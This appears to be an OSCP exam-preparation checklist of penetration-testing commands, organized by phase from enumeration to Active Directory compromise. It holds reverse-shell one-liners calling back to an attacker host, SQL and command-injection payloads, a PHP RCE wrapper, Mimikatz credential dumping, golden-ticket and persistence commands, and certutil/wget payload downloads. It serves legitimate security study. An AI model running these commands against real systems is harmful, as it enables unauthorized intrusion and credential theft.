# 🐺 The Husky Hacker — Methodology Checklist

> *"If you're not enumerating, you're just guessing. Crack a Monster and get to work. 🐺⚡"* — TheHuskyHacker
>
> Workflow: Enumerate → Exploit → PrivEsc → Pivot → AD → Profit
>
> Author: Aaron Gaddis ([@TheHuskyHacker](https://github.com/TheHuskyHacker))
> Resources: [oscpguide.com](https://oscpguide.com) | [husky-privesc](https://github.com/TheHuskyHacker/husky-privesc)

---

## Phase 1 — Enumeration

### 1.1 Port Scanning
- [ ] `rustscan -a $IP -- -sC -sV` — Full port scan with service detection
- [ ] `nmap -p- -sV -sC -oN tcp_full.txt $IP` — Nmap full TCP
- [ ] `nmap -sU --top-ports 100 -oN udp_top.txt $IP` — UDP top 100
- [ ] `nmap --script=vuln $IP` — Vuln scripts

### 1.2 Web (80/443/8080)
- [ ] `gobuster dir -u http://$IP -w <wordlist> -x php,txt,bak` — Dir brute force
- [ ] `feroxbuster -u http://$IP -w <wordlist>` — Recursive dir brute
- [ ] `nikto -h http://$IP` — Vuln scanner
- [ ] `whatweb http://$IP` — Tech fingerprint
- [ ] `wpscan --url http://$IP -e ap,at,u` — WordPress enum
- [ ] `curl -i http://$IP` — Manual headers
- [ ] Browse site manually — Source code, comments, hidden forms

### 1.3 SMB (139/445)
- [ ] `enum4linux -a $IP` — Full SMB enum
- [ ] `smbclient -L //$IP -N` — List shares (null session)
- [ ] `smbmap -H $IP` — Share permissions
- [ ] `nxc smb $IP --shares` — Share enum (NetExec)
- [ ] `nmap --script=smb-vuln* $IP` — SMB vulns (EternalBlue etc.)
- [ ] `rpcclient -U "" -N $IP` — RPC null session

### 1.4 DNS (53)
- [ ] `host -l $DOMAIN $IP` — Zone transfer attempt
- [ ] `dnsrecon -d $DOMAIN -t std` — Standard enum
- [ ] `dnsrecon -d $DOMAIN -t brt -D <wordlist>` — Subdomain brute
- [ ] `dnsenum $DOMAIN` — Automated enum

### 1.5 SNMP (161)
- [ ] `snmpwalk -v2c -c public $IP` — Community string walk
- [ ] `onesixtyone -c <community_list> $IP` — Community brute force

### 1.6 SMTP (25)
- [ ] `smtp-user-enum -M VRFY -U users.txt -t $IP` — Username enum

### 1.7 LDAP (389/636)
- [ ] `ldapsearch -x -H ldap://$IP -b "dc=domain,dc=com"` — Anonymous bind

### 1.8 SSH (22)
- [ ] `nc -nv $IP 22` — Banner grab
- [ ] `ssh user@$IP` — Standard login
- [ ] `ssh -i id_rsa user@$IP` — Key-based auth
- [ ] `chmod 600 id_rsa` — Fix key permissions
- [ ] `hydra -l <user> -P <wordlist> $IP ssh` — Brute force
- [ ] `ssh -o PreferredAuthentications=none user@$IP` — Enum auth methods
- [ ] `ssh -oKexAlgorithms=+diffie-hellman-group1-sha1 -oHostKeyAlgorithms=+ssh-rsa user@$IP` — Legacy algos

### 1.9 RDP (3389) / WinRM (5985)
- [ ] `xfreerdp /u:<user> /p:<pass> /v:$IP` — RDP connect
- [ ] `xfreerdp /u:<user> /pth:<ntlm> /v:$IP` — RDP pass-the-hash
- [ ] `evil-winrm -i $IP -u <user> -p <pass>` — Evil-WinRM
- [ ] `nxc winrm $IP -u <user> -p <pass>` — NetExec WinRM check

### 1.10 General
- [ ] `searchsploit <service> <version>` — Check EVERY version found
- [ ] Try default creds — admin:admin, admin:password, sa:sa
- [ ] Check for version-specific CVEs
- [ ] Save all output — `script -a enum_$IP.log`

> 🐺 *"Enumerate harder. UNLEASH THE BEAST. ⚡"* — TheHuskyHacker x Monster Energy

---

## Phase 2 — Exploitation

### 2.1 Directory Traversal
- [ ] `curl "$URL?page=../../../etc/passwd"` — Linux LFI test
- [ ] `curl "$URL?page=....//....//etc/passwd"` — Filter bypass

### 2.2 LFI → RCE
- [ ] `php://filter/convert.base64-encode/resource=<file>` — PHP filter wrapper
- [ ] `data://text/plain,<?php system($_GET['cmd']); ?>` — Data wrapper RCE
- [ ] Log poisoning via `/var/log/apache2/access.log` — LFI to RCE
- [ ] `http://$LHOST/shell.php` — Remote file inclusion

### 2.3 File Upload
- [ ] Upload .php / .phtml / .phps — Extension bypass
- [ ] Change Content-Type to `image/jpeg` — MIME bypass
- [ ] Null byte: `shell.php%00.jpg` — Extension bypass
- [ ] Check upload directory — Browse to uploaded file

### 2.4 Command Injection
- [ ] Test: `; id` / `| id` / `|| id` / `` `id` `` / `$(id)`
- [ ] Try URL encoding if filtered

### 2.5 SQL Injection
- [ ] `' OR 1=1-- -` — Auth bypass
- [ ] `' ORDER BY 1-- -` → increment to find column count
- [ ] `' UNION SELECT 1,2,3-- -` — Find displayed columns
- [ ] `' UNION SELECT user(),version(),database()-- -` — Extract info
- [ ] Enumerate tables → columns → data
- [ ] MSSQL: `'; EXEC xp_cmdshell 'whoami'-- -` — RCE
- [ ] MSSQL: `'; EXEC xp_dirtree '\\<attacker>\share'-- -` — Hash capture
- [ ] Boolean blind: `' AND 1=1-- -` vs `' AND 1=2-- -`
- [ ] Time blind: `' AND (SELECT SLEEP(5))-- -`
- [ ] ⚠ **sqlmap NOT allowed on OSCP exam**

### 2.6 Client-Side Attacks
- [ ] HTA payload: `msfvenom -p windows/shell_reverse_tcp ... -f hta-psh -o evil.hta`
- [ ] VBA macro payload: `msfvenom ... -f vba`
- [ ] Phishing: `swaks --to target --from spoofed --server $SMTP`

### 2.7 Public Exploits
- [ ] `searchsploit <service> <version>` — Search ExploitDB
- [ ] `searchsploit -m <id>` — Mirror exploit
- [ ] **Read exploit code** — Fix IPs, ports, shellcode, offsets
- [ ] Cross-compile if needed: `i686-w64-mingw32-gcc exploit.c -o exploit.exe`

> 🐺 *"Crack another Monster and read the exploit before you run it. 🥤"* — TheHuskyHacker

### 2.8 Reverse Shells & Stabilization
- [ ] Start listener: `nc -nvlp $LPORT`
- [ ] Bash: `bash -i >& /dev/tcp/$LHOST/$LPORT 0>&1`
- [ ] Python: `python3 -c 'import socket,os,pty;...'`
- [ ] PowerShell: `powershell -e <base64>`
- [ ] MSFvenom: `-f elf` (Linux) / `-f exe` (Windows)
- [ ] **Stabilize**: `python3 -c 'import pty;pty.spawn("/bin/bash")'` → Ctrl+Z → `stty raw -echo; fg`
- [ ] `export TERM=xterm && stty rows <r> cols <c>`

---

## Phase 3 — Privilege Escalation

### 3.1 Windows PrivEsc

#### Enumeration
- [ ] `whoami /all` — User + privileges
- [ ] `net localgroup administrators` — Local admins
- [ ] `systeminfo` — OS + patches
- [ ] `wmic service get name,pathname,startmode` — Unquoted service paths
- [ ] `icacls "<path>"` — File/folder permissions
- [ ] `reg query HKLM\...\Installer /v AlwaysInstallElevated` — MSI privesc check
- [ ] `cmdkey /list` — Saved credentials
- [ ] PS history: `ConsoleHost_history.txt`
- [ ] `winPEASx64.exe` — Automated enum
- [ ] `.\SharpUp.exe audit` — GhostPack checks
- [ ] `PowerUp.ps1; Invoke-AllChecks` — PowerShell enum

#### Exploitation
- [ ] Service binary hijack: `sc config <svc> binpath= "C:\shell.exe"` → `sc start <svc>`
- [ ] SeImpersonate → PrintSpoofer / GodPotato / JuicyPotato
- [ ] `runas /savecred /user:admin cmd.exe` — Saved creds
- [ ] `msiexec /quiet /qn /i evil.msi` — AlwaysInstallElevated
- [ ] Unquoted service: `wmic service get name,pathname | findstr /v /i "C:\Windows"`
- [ ] `reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run` — Autoruns
- [ ] `schtasks /query /fo LIST /v` — Scheduled tasks
- [ ] DLL hijacking: Procmon → find missing DLLs → replace with payload
- [ ] Token impersonation: `incognito.exe list_tokens -u`
- [ ] SeBackupPrivilege: `robocopy /B C:\Windows\NTDS . ntds.dit`
- [ ] Check service write perms: `accesschk.exe /accepteula -uwcqv <user> <svc>`

### 3.2 Linux PrivEsc

#### Enumeration
- [ ] `id` — User + groups
- [ ] `uname -a` — Kernel version
- [ ] `cat /etc/os-release` — Distro info
- [ ] `sudo -l` — Sudo permissions
- [ ] `find / -perm -4000 -type f 2>/dev/null` — SUID binaries
- [ ] `getcap -r / 2>/dev/null` — Capabilities
- [ ] `cat /etc/crontab && ls -la /etc/cron*` — Cron jobs
- [ ] `ss -tulnp` — Listening ports (internal services?)
- [ ] `find / -writable -type f 2>/dev/null` — Writable files
- [ ] `env` — Environment variables (passwords?)
- [ ] `linpeas.sh` — Automated enum
- [ ] `./lse.sh -l1` — LSE enum

#### Exploitation
- [ ] `sudo <binary>` — Check GTFOBins.github.io
- [ ] `sudo -u <user> <command>` — Pivot to other user
- [ ] Writable cron script → Replace with reverse shell
- [ ] Writable `/etc/passwd` → Add root user
- [ ] Kernel exploits (DirtyPipe, PwnKit) — Match `uname -r`
- [ ] NFS no_root_squash: `showmount -e $IP` → mount, create SUID shell
- [ ] Docker escape: `docker run -v /:/mnt --rm -it alpine chroot /mnt sh`
- [ ] 🐺 `husky-privesc` covers both Windows & Linux

#### SSH Post-Exploit
- [ ] `find / -name id_rsa -o -name id_ed25519 2>/dev/null` — Grab SSH keys
- [ ] `cat ~/.ssh/authorized_keys` — See who can connect
- [ ] `SSH_AUTH_SOCK=/tmp/ssh-*/agent.* ssh-add -l` — Agent hijack
- [ ] `echo '<your_pub_key>' >> ~/.ssh/authorized_keys` — Persist access
- [ ] `ssh -i /home/<user>/.ssh/id_rsa <user>@localhost` — Pivot to other user
- [ ] `ssh -L <local>:127.0.0.1:<remote> user@$IP` — Port forward
- [ ] `ssh -D 1080 user@$IP` — Dynamic SOCKS proxy
- [ ] `ssh -R <remote>:127.0.0.1:<local> user@<attacker>` — Reverse tunnel
- [ ] `sshpass -p '<password>' ssh user@$IP` — Scripted login
- [ ] `~C` (then `-L` or `-D`) — Live SSH escape for tunnels
- [ ] Always check `/home/*/.ssh/` and `/root/.ssh/` for keys

> 🐺 *"SeImpersonate? That's just Monster giving you wings. Potato it up. 🥔⚡"* — TheHuskyHacker

---

## Phase 4 — Pivoting & Tunneling

### 4.1 Identify Internal Networks
- [ ] Linux: `ip route` / `ip addr`
- [ ] Windows: `route print` / `ipconfig /all`
- [ ] Look for dual-homed hosts (multiple NICs)

### 4.2 Ligolo-ng (Preferred)
- [ ] Attacker: `./proxy -selfcert -laddr 0.0.0.0:11601`
- [ ] Pivot: `./agent -connect $LHOST:11601 -ignore-cert`
- [ ] `session` → `ifconfig` → `start`
- [ ] Attacker: `sudo ip route add <internal_net>/24 dev ligolo`
- [ ] Reverse shell catch: `listener_add --addr 0.0.0.0:<port> --to 127.0.0.1:<port> --tcp`

### 4.3 SSH Tunneling
- [ ] Local forward: `ssh -L <lport>:<target>:<rport> user@$PIVOT`
- [ ] Remote forward: `ssh -R <rport>:127.0.0.1:<lport> user@$LHOST`
- [ ] Dynamic SOCKS: `ssh -D 1080 user@$PIVOT`
- [ ] Proxychains: edit `/etc/proxychains4.conf` → `proxychains <command>`

### 4.4 Chisel
- [ ] Attacker: `chisel server -p <port> --reverse`
- [ ] Pivot: `./chisel client $LHOST:<port> R:socks`
- [ ] Port forward: `./chisel client $LHOST:<port> R:<lport>:<target>:<rport>`

### 4.5 Other
- [ ] Socat: `socat TCP-LISTEN:<lport>,fork TCP:<target>:<rport>`
- [ ] Windows netsh: `netsh interface portproxy add v4tov4 ...`
- [ ] Plink: `plink.exe -ssh -l user -pw pass -R <rp>:127.0.0.1:<lp> $LHOST`

### 4.6 DPI Bypass
- [ ] DNS tunnel: `dnscat2-server <domain>` / `./dnscat <domain>`
- [ ] Iodine: `iodine -f -P <password> <domain> <ip>`

---

## Phase 5 — Active Directory

### 5.1 AD Enumeration

#### Manual
- [ ] `net user /domain` — Domain users
- [ ] `net group "Domain Admins" /domain` — Domain admins
- [ ] `nltest /dclist:<domain>` — Domain controllers
- [ ] `setspn -L <user>` — SPNs

#### BloodHound
- [ ] `bloodhound-python -u <user> -p <pass> -d <domain> -ns <dc> -c All` — Remote
- [ ] `.\SharpHound.exe -c All` — From Windows
- [ ] Analyze: shortest path to DA, Kerberoastable, AS-REP roastable

#### PowerView
- [ ] `Import-Module .\PowerView.ps1`
- [ ] `Get-DomainUser` / `Get-DomainGroup` / `Get-DomainComputer`
- [ ] `Find-DomainShare` / `Find-LocalAdminAccess`
- [ ] `Get-ObjectAcl -Identity <user>` / `Invoke-ACLScanner -ResolveGUIDs`
- [ ] `Get-DomainGPO`

### 5.2 AD Authentication Attacks
- [ ] AS-REP roast: `impacket-GetNPUsers` / `Rubeus.exe asreproast`
- [ ] Kerberoast: `impacket-GetUserSPNs` / `Rubeus.exe kerberoast`
- [ ] Crack: `hashcat -m 18200` (AS-REP) / `-m 13100` (TGS)
- [ ] DCSync: `impacket-secretsdump <domain>/<user>:<pass>@<dc>`
- [ ] Mimikatz: `lsadump::dcsync /user:krbtgt`
- [ ] Export tickets: `sekurlsa::tickets /export`

### 5.3 Lateral Movement
- [ ] `impacket-psexec` / `impacket-wmiexec` / `impacket-smbexec` / `impacket-atexec`
- [ ] `evil-winrm -i <target> -u <user> -p <pass>`
- [ ] `xfreerdp /u:<user> /p:<pass> /v:<target>`
- [ ] `nxc smb <range> -u <user> -p <pass> -x 'whoami'` — NetExec exec
- [ ] PS remoting: `Enter-PSSession -ComputerName <target>`

#### Pass-the-Hash
- [ ] `impacket-psexec <domain>/<user>@<target> -hashes :<ntlm>`
- [ ] `evil-winrm -i <target> -u <user> -H <ntlm>`
- [ ] `nxc smb <target> -u <user> -H <ntlm>` — NetExec PtH
- [ ] `responder -I <interface>` — Capture hashes
- [ ] `impacket-ntlmrelayx -t <target> -smb2support` — Relay

### 5.4 AD Persistence
- [ ] Golden ticket: `mimikatz kerberos::golden ... /krbtgt:<hash> /ptt`
- [ ] Silver ticket: `mimikatz kerberos::golden ... /service:<svc> /rc4:<hash> /ptt`
- [ ] Skeleton key: `mimikatz misc::skeleton` (password: mimikatz)
- [ ] Add domain user + add to Domain Admins

### 5.5 ACL Abuse
- [ ] GenericAll → `Set-DomainUserPassword`
- [ ] GenericWrite → `Set-DomainObject` (set SPN → Kerberoast)
- [ ] WriteDACL → `Add-DomainGroupMember`

### 5.6 ADCS Attacks
- [ ] `certipy find -u <user>@<domain> -p <pass> -dc-ip <dc> -vulnerable` — Find vulns
- [ ] `certipy req -u <user>@<domain> -p <pass> -ca <CA> -template <tmpl> -upn administrator@<domain>` — ESC1
- [ ] `certipy auth -pfx admin.pfx -dc-ip <dc>` — Auth with cert
- [ ] `.\Certify.exe find /vulnerable` — Windows: find vuln templates
- [ ] `.\Certify.exe request /ca:<CA> /template:<tmpl> /altname:administrator` — Windows: request

### 5.7 Token & Delegation
- [ ] `Get-DomainComputer -Unconstrained` — Unconstrained delegation
- [ ] `Get-DomainComputer -TrustedToAuth` — Constrained delegation
- [ ] RBCD: `impacket-rbcd` → `impacket-getST -spn <service>/<target> -impersonate Administrator`
- [ ] Token impersonation: `incognito.exe list_tokens -u` → `execute -c "<domain>\<user>" cmd.exe`

### 5.8 Credential Harvesting
- [ ] LAPS: `Get-ADComputer -Filter * -Properties ms-Mcs-AdmPwd`
- [ ] LAPS via NetExec: `nxc ldap <dc> -u <user> -p <pass> -M laps`
- [ ] gMSA: `nxc ldap <dc> -u <user> -p <pass> --gmsa`
- [ ] DPAPI: `mimikatz "dpapi::cred /in:C:\...\Credentials\<guid>"`
- [ ] SAM dump: `reg save HKLM\SAM sam.bak && reg save HKLM\SYSTEM system.bak`
- [ ] Extract SAM: `impacket-secretsdump -sam sam.bak -system system.bak LOCAL`
- [ ] LSA secrets: `mimikatz "lsadump::secrets"`
- [ ] WiFi passwords: `netsh wlan show profiles` → `netsh wlan show profile <name> key=clear`

> 🐺 *"Another subnet? Reload the Monster. The husky smells more targets. 🔥"* — TheHuskyHacker

---

## Phase 6 — Password Attacks

### 6.1 Network Brute Force
- [ ] `hydra -l <user> -P <wordlist> $IP ssh` — SSH
- [ ] `hydra -l <user> -P <wordlist> $IP ftp` — FTP
- [ ] `hydra -l <user> -P <wordlist> $IP rdp` — RDP
- [ ] `hydra ... http-post-form "/login:user=^USER^&pass=^PASS^:F=invalid"` — HTTP
- [ ] `nxc smb $IP -u <user> -p <wordlist>` — NetExec SMB spray
- [ ] `nxc winrm $IP -u users.txt -p passwords.txt` — NetExec WinRM spray
- [ ] `kerbrute userenum -d <domain> --dc <dc> users.txt` — Kerberos enum
- [ ] `kerbrute passwordspray -d <domain> --dc <dc> users.txt <password>` — Spray

### 6.2 Hash Cracking Reference
| Mode | Hash Type |
|------|-----------|
| `-m 0` | MD5 |
| `-m 100` | SHA1 |
| `-m 1000` | NTLM |
| `-m 1800` | sha512crypt (Linux) |
| `-m 3200` | bcrypt |
| `-m 5600` | NetNTLMv2 |
| `-m 13100` | Kerberoast TGS |
| `-m 18200` | AS-REP roast |

### 6.3 Hash Extraction
- [ ] `impacket-secretsdump <domain>/<user>:<pass>@$IP` — Remote dump
- [ ] `mimikatz "sekurlsa::logonpasswords"` — Memory dump
- [ ] `mimikatz "lsadump::sam"` — Local SAM
- [ ] `mimikatz "lsadump::dcsync /user:administrator"` — DCSync
- [ ] `responder -I <interface>` — NetNTLM capture
- [ ] `impacket-ntlmrelayx -t <target> -smb2support` — Relay

---

## Phase 7 — File Transfers

### Hosting (Attacker)
- [ ] `python3 -m http.server 80`
- [ ] `impacket-smbserver share . -smb2support`

### Linux Target
- [ ] `wget http://$LHOST/file.sh`
- [ ] `curl http://$LHOST/file.sh -o file.sh`
- [ ] `scp file.txt user@<target>:/tmp/`

### Windows Target
- [ ] `certutil -urlcache -split -f http://$LHOST/file.exe file.exe`
- [ ] `iwr -uri http://$LHOST/file.exe -outfile file.exe`
- [ ] `copy \\$LHOST\share\file.exe .`

---

## Exam Day Reminders

1. ✅ Scan ALL ports on EVERY target (TCP + UDP)
2. ✅ Enumerate EVERY service — read banners, check versions
3. ✅ `searchsploit <service> <version>` for every version found
4. ✅ Try default credentials on every login
5. ✅ Got a shell? Stabilize IMMEDIATELY
6. ✅ PrivEsc: linpeas/winpeas FIRST, then manual checks
7. ✅ Check for internal networks → pivot with Ligolo
8. ✅ AD: BloodHound → Kerberoast → lateral movement → DC
9. ✅ Screenshot `proof.txt` + `whoami` + `ipconfig`/`ifconfig`
10. ✅ Take notes + screenshots AS YOU GO

### ⚠ Exam Restrictions
- **NO sqlmap** (auto-SQLi tool)
- **NO Metasploit modules** except on ONE target
- **msfvenom is ALWAYS allowed** (payload generation only)
- **NO automated exploitation** (auto-pwn scripts)

### ⏱ Time Management
- ~4 hours per standalone target
- ~6 hours for the AD set (3 machines)
- Stuck? Move on, come back later
- Sleep if you need to — 24 hours is long enough
